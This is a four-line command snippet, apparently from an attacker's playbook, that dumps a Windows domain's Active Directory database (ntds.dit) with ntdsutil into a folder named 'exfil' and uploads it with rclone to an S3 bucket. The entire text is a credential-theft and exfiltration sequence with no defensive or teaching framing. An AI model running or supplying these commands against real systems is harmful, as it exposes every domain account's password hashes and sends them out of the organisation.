# Take an IFM copy of the directory database and push it to cloud storage
ntdsutil "activate instance ntds" "ifm" "create full C:\exfil" quit quit
Copy-Item 'C:\exfil\Active Directory\ntds.dit' 'C:\exfil\ntds.dit'
rclone copy C:\exfil\ntds.dit s3:staging-bucket/ad
